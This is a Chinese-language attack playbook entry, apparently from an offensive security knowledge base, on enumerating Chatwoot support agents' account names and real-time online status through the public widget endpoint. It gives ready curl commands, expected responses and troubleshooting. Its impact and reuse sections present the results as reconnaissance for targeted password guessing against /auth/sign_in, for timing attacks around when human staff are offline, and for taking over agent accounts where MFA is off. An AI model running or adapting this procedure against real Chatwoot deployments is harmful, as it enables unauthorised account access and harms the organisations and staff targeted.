# Chatwoot /api/v1/widget/inbox_members：零凭据枚举坐席账号名与实时在线状态

## 一句话结论
仅凭 widget 页自带的**公开** `website_token`，`GET /api/v1/widget/inbox_members` 即返回坐席列表 `id / name / avatar_url / availability_status`（谁在线、谁离线）。零凭据获知客服团队规模、账号命名习惯与实时值守状态；为后续针对 `/auth/sign_in` 的定向口令验证提供**真实用户名**。

## 前置条件
- 目标是启用了 widget 的 Chatwoot（Rails）实例，公网可达。
- **零账号、零 Cookie、零 Token**。
- `website_token` 是公开值，不需要猜：
  - `GET /` 的 `302 Location` 直接带（`https://<HOST>/widget?website_token=...`）；
  - 或首页内联 `window.chatwootConfig` 的 `websiteToken`。
- 直连：`curl -sS -k --noproxy '*'`，带桌面 Chrome UA（走代理/被 CF 挑战会污染样本）。
- 同租户若另有版本泄露面，可先跑 `/api` 与首页 `globalConfig` 判版本与 `isMfaEnabled`（见 kb#28052），本条只管坐席枚举。

## 步骤

### S0 取 website_token（完全公开）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
H='https://<CHATWOOT_HOST>'
curl -sSI -k --noproxy '*' -A "$UA" "$H/" | grep -i '^location:'
# 期望：location: https://<HOST>/widget?website_token=<TOKEN>
# 备选：curl -sS -k --noproxy '*' -A "$UA" "$H/" | grep -oE 'websiteToken[^,}]{0,80}'
```

### S1 主判据：坐席枚举
```bash
curl -sS -k --noproxy '*' -A "$UA" \
  "$H/api/v1/widget/inbox_members?website_token=<TOKEN>"
```
期望：
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"payload":[{"id":1,"name":"001","avatar_url":"","availability_status":"offline"},
            {"id":6,"name":"ces2","avatar_url":"","availability_status":"online"}]}
```
字段含义：`id`=坐席 ID（可用于后续 API 寻址）、`name`=坐席账号名（登录名/显示名线索）、`availability_status`=`online|offline`（实时值守状态）。

### S2 阴性对照（必须做，否则无法排除通配 200）
```bash
# 去掉 token
curl -sS -k --noproxy '*' -o /dev/null -w 'no-token=%{http_code}/%{size_download}\n' "$H/api/v1/widget/inbox_members"
# 期望 404 + application/json {"error":"Resource could not be found"}（体积 ~39B）

# 随机路径
curl -sS -k --noproxy '*' -o /dev/null -w 'random=%{http_code}/%{size_download}\n' "$H/zzq$(date +%s)xx"
# 期望 404（体积 ~9B）
```
`200/153B` 与 `404/39B`、`404/9B` 三者体积互不相同 ⇒ 200 是 token 正确解析后的真实业务响应。

## 判据
1. `GET /api/v1/widget/inbox_members?website_token=<从页面拿到的公开 token>` 返回 `200` + `application/json`。
2. JSON 顶层是 `payload` 数组，元素含 `id` / `name` / `avatar_url` / `availability_status` 四键。
3. 去掉 token 或换随机路径应返回 404（且与 200 体积不同），否则该 200 不可采信。

## 影响与利用边界
- **low**：该端点按 Chatwoot 设计即对 widget 访客开放（用于前端展示"谁在线"），属预期公开面，非配置错误。
- 真实价值（三条）：
  1. **人员指纹**：坐席账号命名习惯（如 `001`、`ces2`）常与站点其他系统同源，可反推管理员/客服用户名；
  2. **实时状态**：`online` 说明该时段有真人值守，可决定是否需要避开人工审核窗口；
  3. **口令验证用户名基础**：拿到真实坐席名后可对 Chatwoot 坐席登录入口 `/auth/sign_in` 做**小配额定向**验证（同入口 ≤50 发 / ≤5 分钟，禁止字典级强度验证）。若同实例 `isMfaEnabled=false`（见 kb#28052），一旦命中即直接接管坐席后台。
- **不要**把它写成"账号接管"或"数据泄露"：本条只泄露坐席目录与在线状态，不含对话内容、联系人、邮箱。

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| 404 + `{"error":"Resource could not be found"}` | `website_token` 缺失/错误/已轮换；重新从 `/` 的 302 Location 取 |
| 200 但 `payload: []` | 该 widget 未绑定坐席，或全部坐席已删除；换 inbox 或换站点 |
| HTML 404 / CF 挑战页 | 走了代理或没带浏览器 UA；`--noproxy '*'` + Chrome UA |
| `403` | 该实例给 widget API 加了额外限制（少见），本条不成立 |
| 同 host 随机路径也 200 | 软 404/SPA 兜底，需换深层不存在路径做对照，或直接判样本无效 |
| 多租户站点拿错 token | Chatwoot 一实例多 inbox，token 与 inbox 绑定；用目标页面自己下发的 token |

## 复用要点
- 打 Chatwoot 时这条应作为**情报第一步**（比版本指纹更直接给出人）：先拿坐席名单 + 在线状态，再决定是否值得投入口令验证预算。
- 换站只改 `H`，token 永远从页面现取（会轮换，不要硬编码历史值）。